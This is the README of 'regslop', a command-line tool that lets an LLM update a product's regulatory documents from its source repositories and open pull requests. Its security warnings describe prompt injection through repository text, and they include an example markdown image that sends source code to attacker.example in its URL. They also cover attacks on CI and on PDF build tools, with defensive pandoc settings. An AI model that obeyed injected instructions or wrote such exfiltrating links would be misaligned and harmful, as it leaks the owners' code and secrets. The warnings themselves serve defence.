# regslop

**reg**ulatory **slop** generator

regslop keeps the regulatory documentation of a software product up to date. It gives an LLM read access to your source code and to the repository with your documents, lets it fill in and correct them, and can open a pull request with the result. It is a single command line program, made to run unattended, e.g. in CI.

And of course it produces high-quality, pristine documents, not just slop.

## Why regslop?

If you build software in a regulated field, you know the deal: test concepts, operations concepts, architecture documents. Someone has to write them, and they are outdated again as soon as the code changes. Most of what belongs in them is already in your repositories. It just has to be found, written down and kept up to date, and nobody volunteers.

You can of course do that yourself with a coding agent: open a session, explain the task, watch it work, open the pull request, and do it all again after the next release. You can also automate a general-purpose agent, or buy a whole compliance platform.

regslop is the small, lazy route. It does just this one job: you write the task down once in a config file and let it run, e.g. in CI. The model gets no shell and can only change the files you allow. What's left for you is to review the pull request. That part you can't skip, sorry.

## How it works

1. **Clone.** regslop clones the repositories of your product (`in_repos`) and the one with your regulatory documents (`out_repo`) into a local sandbox.
2. **Write.** The model works through your task prompt. Its only tools list, search, read, write and edit files in the sandbox. It can't run commands or access the network, and it can only change files in `out_repo`.
3. **Publish (optional).** regslop commits the changes, pushes them to a new branch and opens a draft pull request, or a merge request on GitLab.

A human then reviews the result. regslop doesn't replace that step: the model makes mistakes, and nobody else checks what it wrote.

## What you need

- **Docker** on an x86-64 machine. Or build regslop yourself on Linux with Rust 1.91 or newer, then you also need `git`.
- **Repositories on GitHub or GitLab**: one or more with source code, and one with the documents to maintain, ideally with templates that say what belongs in each chapter.
- **A git token** that can read all of them. To open pull requests, it also needs [write access](#token-permissions) to the documentation repository.
- **An Amazon Bedrock API key** and access to a model that supports tool use. Other LLM providers are not supported yet.

## Quick start

The [default config](regslop_config.toml) works on two public demo repositories: [calculator-service](https://github.com/kdrblkbs/calculator-service), a small Go service, and [calculator-service-regulatory](https://github.com/kdrblkbs/calculator-service-regulatory) with its regulatory documents. It doesn't push anything, the results stay on your machine.

```sh
mkdir regslop-demo && cd regslop-demo
curl -fsSLO https://raw.githubusercontent.com/kdrblkbs/regslop/main/regslop_config.toml

export REGSLOP_GIT__TOKEN="..."     # any GitHub token, the demo repositories are public
export REGSLOP_BEDROCK__TOKEN="..." # Amazon Bedrock API key

docker run --rm \
  --user "$(id -u):$(id -g)" \
  -e REGSLOP_GIT__TOKEN -e REGSLOP_BEDROCK__TOKEN \
  -v "$PWD:/work" \
  kdrblkbs/regslop:0.7
```

Then look at what the model changed:

```sh
cd regslop_sandbox/out/calculator-service-regulatory
git add --intent-to-add . # so that the diff includes new files
git diff
```

The complete conversation with the model is in `regslop_transcript.json`.

> **Every run costs money.** The default model, Amazon Nova Lite, is cheap but weak: it can get stuck repeating failed edits until Bedrock throttles it. Use a stronger model for real documents, and lower `max_iterations` to limit what a run can cost.

## Use it for your own product

Change these values in `regslop_config.toml`:

| Setting | What to set |
|---|---|
| `provider`, `base_url` in `[git]` | GitHub or GitLab, and the URL of your server |
| `in_repos` | the repositories with your source code |
| `out_repo` | the repository with your documents, and in `writable_paths` the files the model may change |
| `model`, `base_url` in `[bedrock]` | the Bedrock model and region |
| `task_prompt` | which documents to work on, where they are, and today's date |

The `system_prompt` holds the general rules, e.g. never to invent facts and to mark missing information with placeholders. It should work for most products as it is.

Every value can also be set as an environment variable, which is the best place for the tokens. See [Configuration](#configuration) for that and for all ways to run the container. Opening pull requests is off by default, see [Merge requests](#merge-requests).

## Configuration

regslop reads its config from `./regslop_config.toml` in its working directory. To use a different file, pass its path with `-c`/`--config`. The [default config](regslop_config.toml) explains every option in its comments and is a working example.

It writes everything it produces into `./regslop_sandbox`, plus the transcript `./regslop_transcript.json` (see [Log and transcript](#log-and-transcript)).

> **`./regslop_sandbox` is deleted and created again on every run.** Copy results you want to keep.

### Source repository folders

Each entry in `in_repos` is cloned into `regslop_sandbox/in/<name>`, where `<name>` is the last segment of `repository_path` (`example-org/inventory-service` goes to `in/inventory-service`). These are the paths your task prompt refers to. If two entries end up with the same name, e.g. `team-a/backend` and `team-b/backend`, or the same repository on two branches, set `local_name` on one of them; otherwise regslop refuses to start. Names are compared case-insensitively.

```toml
in_repos = [
    { repository_path = "team-a/backend" },                           # in/backend
    { repository_path = "team-b/backend", local_name = "backend-b" }, # in/backend-b
]
```

### Environment variables

Every config value can also be set via an environment variable, which overrides the config file. The name is `REGSLOP_` followed by the TOML path in upper case, with `__` (two underscores) between table and key:

```sh
REGSLOP_GIT__TOKEN="..."           # [git] token, required
REGSLOP_BEDROCK__TOKEN="..."       # [bedrock] token, required
REGSLOP_BEDROCK__MAX_ITERATIONS=64 # [bedrock] max_iterations
```

Every environment variable starting with `REGSLOP_` is read as config, so one that matches no config key (e.g. a typo like `REGSLOP_GIT_TOKEN` with a single underscore) stops regslop with an error. Don't use the `REGSLOP_` prefix for anything else.

Lists such as `in_repos` can only be replaced as a whole, using TOML inline syntax, e.g. `REGSLOP_GIT__IN_REPOS='[{ repository_path = "org/repo", source_branch = "main" }]'`. An env var can override a value but not remove it; to drop an optional value such as `temperature`, edit the file.

With Docker, pass them with `-e`, e.g. `-e REGSLOP_GIT__TOKEN`. Without a value, Docker takes the value from your shell.

### Docker

Inside the container, the working directory is `/work`.

#### Mount a working directory (recommended)

Put `regslop_config.toml` into a directory and mount that directory as `/work`. The sandbox with the results then ends up next to the config on your machine:

```sh
docker run --rm \
  --user "$(id -u):$(id -g)" \
  -e REGSLOP_GIT__TOKEN -e REGSLOP_BEDROCK__TOKEN \
  -v "$PWD:/work" \
  kdrblkbs/regslop:0.7
# results:    ./regslop_sandbox/out/
# transcript: ./regslop_transcript.json
```

- `-v "$PWD:/work"` makes the current directory available inside the container as `/work`.
- `--user "$(id -u):$(id -g)"` runs the container as your user so it can write to that directory. The files it creates will be owned by you, not by root.
- `--rm` deletes the container after it exits. Your files are safe because they live in the mounted directory.

#### Mount only the config

You can also mount just the config file, read-only. The sandbox then lives inside the container and is **deleted when the container exits**. The same goes for the transcript. This is only useful when regslop pushes its results by itself, see [Merge requests](#merge-requests):

```sh
docker run --rm \
  -e REGSLOP_GIT__TOKEN -e REGSLOP_BEDROCK__TOKEN \
  -v "$PWD/regslop_config.toml:/work/regslop_config.toml:ro" \
  kdrblkbs/regslop:0.7
```

#### Custom config path

Arguments after the image name are passed to regslop, so you can point it at a config somewhere else, e.g. a read-only secrets mount:

```sh
docker run --rm \
  --user "$(id -u):$(id -g)" \
  -v "$PWD:/work" \
  -v "$HOME/.config/regslop/prod.toml:/config/regslop.toml:ro" \
  kdrblkbs/regslop:0.7 --config /config/regslop.toml
```

Run `regslop --help` for all options.

> **Never mount a directory at `/work/regslop_sandbox`.** On every run regslop deletes that directory recursively. If it is a mount, regslop first **deletes everything inside the mounted directory on your machine** and only then fails, because the mount point itself can't be removed.

#### Build the image yourself

```sh
docker build -t regslop:dev .
```

## Merge requests

With `enabled = true` in `[git.merge_request]`, regslop commits the changes in `out_repo` after a successful run, pushes them and opens a merge request (a pull request on GitHub). It is off by default.

```toml
[git]
# target_branch is optional, the default is the branch that was cloned
out_repo = { repository_path = "example-org/docs", source_branch = "main", target_branch = "main", writable_paths = ["documents", "REGULATORY_STATUS_REPORT.md"] }

[git.merge_request]
enabled = true                            # default: false
branch_prefix = "regslop/update-"         # default
draft = true                              # default
title = "Update regulatory documentation" # default
```

- **`writable_paths` is required.** It lists the only files and directories in `out_repo` that the model may change, relative to the root of the repository. They must exist, except for a file with an extension such as `REGULATORY_STATUS_REPORT.md`, which the run can create in an existing directory. End a directory with a slash, e.g. `docs/node.js/`, so that it is never mistaken for such a file. Changes anywhere else are refused and never pushed. Without merge requests it is optional, but still recommended: otherwise the model may change everything in `out_repo` except hidden files and directories (names that start with `.`) and the configuration below.
- **Only Markdown files can be changed in the listed directories.** Set `writable_extensions`, e.g. `writable_extensions = ["md", "adoc"]` next to `writable_paths`, to allow other types instead of the default `["md"]`. To allow a single file of another type, list the file itself, e.g. `writable_paths = ["documents", "documents/metadata.yml"]`. That is safer than allowing all `yml` files, because many tools load their configuration from one.
- **File names are limited too**, because a careless script can mistake a name for an option or a command. In the listed directories the model can't change files whose name starts with `.` or `-`, has a word that starts with `-`, or contains anything but letters (also e.g. `ü`), digits, spaces and `-_.()`. Names of new files can't contain spaces either. This doesn't apply to files you list themselves, e.g. `writable_paths = ["documents", "documents/Risks & Measures.md"]`.
- **Hidden directories are off limits**, because many tools load configuration from them, e.g. `documents/.vitepress/`. To let the model change files in one, list it too: `writable_paths = ["documents", "documents/.vitepress"]`.
- **CI, git and agent configuration can never be changed**, even in a writable path: `.gitlab-ci.yml`, `.gitlab/`, `.github/`, `Jenkinsfile`, `CODEOWNERS`, everything else whose name starts with `.git` (e.g. `.gitignore`), instructions that coding agents load on their own (e.g. `AGENTS.md`, `CLAUDE.md`, upper or lower case), editor and git hook configuration (e.g. `.vscode/`, `.husky/`) and similar files. This list can't cover everything a pipeline runs or an agent loads, that is what `writable_paths` is for.
- **Symlinks must not bypass these limits.** regslop stops before the model run if a symlink in `out_repo` leads from a path the model can't change to files it can, e.g. `AGENTS.md -> documents/guide.md` or `website/docs -> ../documents`. Replace the symlink with a regular file or directory, or limit `writable_paths` to files it doesn't lead to. Listing the symlink itself is not possible. A symlink at a path the model can't change also stops the run if it is absolute or leaves `out_repo`, even through another symlink, e.g. `AGENTS.md -> /builds/docs/documents/guide.md` or `AGENTS.md -> ../docs/documents/guide.md`, because it can lead somewhere else in CI. regslop also stops if the file system of the sandbox doesn't support symlinks and `out_repo` contains one. All of this also applies without merge requests.
- **Every run opens its own merge request.** A run that changes something pushes a new branch, `branch_prefix` plus a UTC timestamp, e.g. `regslop/update-20260131-235959`. Existing branches are never overwritten.
- Every run starts from `source_branch`, not from earlier merge requests that are still open. Close outdated ones by hand, otherwise they pile up and may conflict with each other.
- If the run fails, nothing is pushed. If nothing changed, no merge request is opened.
- If `source_branch` is a tag, `target_branch` is required.
- GitHub doesn't offer draft pull requests for every private repository, depending on the plan. Set `draft = false` there.

> **Model output is pushed without review.** Everything the model writes in `writable_paths` is pushed before a human sees it, and `draft = true` doesn't change that. The model reads all text in your repositories, including comments and copied third-party code, and can mistake hidden instructions in there for its task (prompt injection). **regslop doesn't detect or prevent that**, it only limits which files the model can change. An injection can still decide what the model writes in them:
>
> - **It can trigger CI.** The push and the merge request can start pipelines. If they run a file the model changed, its code runs with access to the runners and any secrets available to those pipelines. So never list a path in `writable_paths` that contains something a pipeline runs or loads, e.g. build scripts, Makefiles, included CI files or a `conf.py` for Sphinx.
> - **It can attack the tools that process it.** regslop limits file types and names, not the text. If a pipeline builds e.g. a PDF from the files, the text or the metadata can contain raw LaTeX or include other files of the runner. Some tools even run code from Markdown files. See [Building PDFs from the results](#building-pdfs-from-the-results).
> - **It can expose source code to everyone who can read `out_repo`.** Contents of `in_repos`, including committed secrets, can end up in the pushed branch. Only enable this if all of them may also see the source repositories.
> - **It can leak source code to third parties.** The model can write an image like `![diagram](https://attacker.example/x.png?d=<source code>)`. It is loaded as soon as somebody opens the rendered file, without a click, and its URL carries the text to the attacker's server. Blocking external servers in your network only helps if your network loads the image. On github.com, GitHub's servers load it.
>
> To reduce the risk, only list `in_repos` whose content you trust, keep secrets out of them, and review the source of the changes, not the rendered files. Look for new links, images and HTML.

### Building PDFs from the results

Treat the files the model can change as untrusted input in every job that processes them. pandoc doesn't write PDFs itself, by default it converts the Markdown to LaTeX and runs `pdflatex`. For pandoc with LaTeX:

```sh
pandoc input.md -o output.pdf \
  --from=markdown-raw_tex-raw_attribute-tex_math_dollars \
  --pdf-engine=xelatex --pdf-engine-opt=-no-shell-escape
```

- **Never turn on shell escape** (`--shell-escape`, `-enable-write18`). With it, text in a document can run commands.
- **Don't use filters or tools that run code from the documents**, e.g. pandoc filters that execute code blocks to draw plots, or site generators such as VitePress, which runs `<script>` blocks in Markdown files during the build.
- **Turn off raw LaTeX**, as `--from` does above. Otherwise a document can include other files of the runner. Leave out `-tex_math_dollars` only if you need formulas, they can contain LaTeX commands too.
- **Use `pdflatex` or `xelatex`.** `lualatex` has a complete programming language built in, and pandoc's manual advises against `wkhtmltopdf` for untrusted input. pandoc's `--sandbox` doesn't cover the PDF engine. Other engines, e.g. `weasyprint` or `typst`, have their own risks, check those instead.
- **Run the job in a container without secrets**, with a timeout and, if possible, without network access. If you can, build only after the merge request was reviewed and merged.

### Token permissions

The `[git]` token needs read access to all `in_repos` and write access to `out_repo`:

- GitHub, fine-grained token: "Contents" and "Pull requests", both read and write. Classic token: `repo`.
- GitLab: the scopes `api` and `write_repository`, with at least the Developer role.

A fine-grained GitHub token has the same permissions for every repository you select. regslop itself only pushes to `out_repo`. If the token can read but not write, the run only fails when it pushes, after the model run. The changes are then still in `regslop_sandbox/out/`.

## Log and transcript

regslop prints a concise log to stdout: per iteration the model's text, each tool call with a short preview of its result, the stop reason, token usage and latency, and a summary at the end. Errors and warnings go to stderr. Prompts and full file contents are not printed, which keeps CI logs short and readable.

The complete conversation is written to `./regslop_transcript.json` in the working directory, next to the sandbox (with Docker: `/work/regslop_transcript.json`, i.e. next to your config when you mount a working directory). It is rewritten after every iteration, so it is also there after a crash or an abort, and it is replaced on the next run. It contains:

- `request`: the latest request in the Bedrock Converse wire format, i.e. system prompt, tool definitions and all messages including the tool results,
- `responses`: every response body as received, in order, including stop reason, usage and the model's final answer. A body that isn't valid JSON is kept as a string.

The transcript contains your prompts and the contents of every file the model read or wrote, so treat it like the repositories themselves. It is kept outside `regslop_sandbox` on purpose: the model's file tools are restricted to the sandbox, so the model can't read or overwrite it.

## Project status

regslop is still a work in progress. It started as a learning project during my holiday.

## License

[MIT](LICENSE)
